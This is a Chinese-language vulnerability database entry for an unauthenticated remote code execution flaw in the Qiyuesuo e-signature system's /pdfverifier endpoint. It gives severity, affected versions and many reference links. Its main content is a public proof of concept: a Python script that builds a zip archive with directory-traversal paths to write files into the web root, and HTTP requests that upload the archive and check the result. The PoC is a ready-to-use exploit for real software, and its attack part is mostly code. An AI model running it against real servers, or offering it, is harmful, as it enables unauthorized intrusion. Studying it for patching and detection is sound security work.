---
title: 契约锁-电子签章系统 pdfverifier 远程代码执行漏洞
cve: ''
severity: 严重
type: 远程代码执行
vendor: ''
product: 契约锁 电子签章系统
published: '2025-07-10 21:46:02'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/9cb4deef-4317-4e78-89eb-c20d5768f27c
biupoc_url: https://poc.biu.life/ti/bk0iNWAJkWA4Fvslc13fNg98C74sE-sD_5qQ1HuELejMbDwVIwUhm-GvIOXt_N-us5_NTT6I8SqwauAO2pCO1vw2sp7widZPg8H-bfBB--6a8D_hs70ihLVBAtA
references:
- https://www.cnblogs.com/cwkiller/p/19000543
- https://blog.csdn.net/murphysec/article/details/149302984
- https://cloud.tencent.com/developer/article/2570570
- https://cn-sec.com/archives/tag/%E5%A5%91%E7%BA%A6%E9%94%81
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E7%B3%BB%E7%BB%9F/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E5%B9%B3%E5%8F%B0ukeysign%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/murphysec/article/details/149319661
- https://cn-sec.com/archives/4249896.html
- https://cn-sec.com/archives/4250208.html
- https://www.ctfiot.com/214707.html
- https://stack.chaitin.com/vuldb/detail/1eceadb5-c17a-4d5e-a958-7496dbcf9d72
- https://le1a.github.io/
- https://xz.aliyun.com/news/18520
- https://blog.csdn.net/baidu_25299117/article/details/139990814
---

# 契约锁-电子签章系统 pdfverifier 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bk0iNWAJkWA4Fvslc13fNg98C74sE-sD_5qQ1HuELejMbDwVIwUhm-GvIOXt_N-us5_NTT6I8SqwauAO2pCO1vw2sp7widZPg8H-bfBB--6a8D_hs70ihLVBAtA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程代码执行
- **影响产品**：契约锁 电子签章系统
- **收录日期**：2025-07-10 21:46:02
- **PoC 状态**：Public

## 描述

2025年07月07日，契约锁发布安全补丁修复了远程代码执行漏洞。该漏洞允许未授权攻击者通过特定方式在服务器上执行任意代码。由于该漏洞利用难度较低，建议相关用户及时更新安全补丁进行修复。影响版本：4.3.8 <= 契约锁 <= 5.x.x && 补丁版本 < 2.1.84.0.x <= 契约锁 <= 4.3.7 && 补丁版本 < 1.3.8

## PoC

```http
import zipfile
from base64 import b64encode
import tempfile

with tempfile.NamedTemporaryFile(suffix='.zip') as tmp_zip:
    with zipfile.ZipFile(tmp_zip, 'w') as new_zip:
        file_name = '8b65bc0880023dc52a55'
        #Linux
        new_zip.writestr(
            f"{'../' * 500}proc/self/cwd/resources/css/{file_name}.css",
            b"https://www.qiyuesuo.com/more/security/servicepack"
        )
        #Windows
        new_zip.writestr(
            f"{'../' * 500}qiyuesuo/security/resources/css/{file_name}.css",
            b"https://www.qiyuesuo.com/more/security/servicepack"
        )

    tmp_zip.seek(0)
    print(b64encode(tmp_zip.read()).decode())


POST /pdfverifier HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=f11cab403f27e81fb32bf82855f49809

--f11cab403f27e81fb32bf82855f49809
Content-Disposition: form-data; name="file"; filename="f11cab403f27e81fb32bf82855f49809.ofd"

{{base64dec(压缩包内容)}}
--f11cab403f27e81fb32bf82855f49809--

GET /qyswebapp/assets/css/8b65bc0880023dc52a55.css HTTP/1.1
```

独立文件：[`pocs/2025/2025_契约锁-电子签章系统-pdfverifier-远程代码执行漏洞.http`](../../pocs/2025/2025_契约锁-电子签章系统-pdfverifier-远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/9cb4deef-4317-4e78-89eb-c20d5768f27c
- https://www.cnblogs.com/cwkiller/p/19000543
- https://blog.csdn.net/murphysec/article/details/149302984
- https://cloud.tencent.com/developer/article/2570570
- https://cn-sec.com/archives/tag/%E5%A5%91%E7%BA%A6%E9%94%81
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E7%B3%BB%E7%BB%9F/%E5%A5%91%E7%BA%A6%E9%94%81%E7%94%B5%E5%AD%90%E7%AD%BE%E7%AB%A0%E5%B9%B3%E5%8F%B0ukeysign%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/murphysec/article/details/149319661
- https://cn-sec.com/archives/4249896.html
- https://cn-sec.com/archives/4250208.html
- https://www.ctfiot.com/214707.html
- https://stack.chaitin.com/vuldb/detail/1eceadb5-c17a-4d5e-a958-7496dbcf9d72
- https://le1a.github.io/
- https://xz.aliyun.com/news/18520
- https://blog.csdn.net/baidu_25299117/article/details/139990814
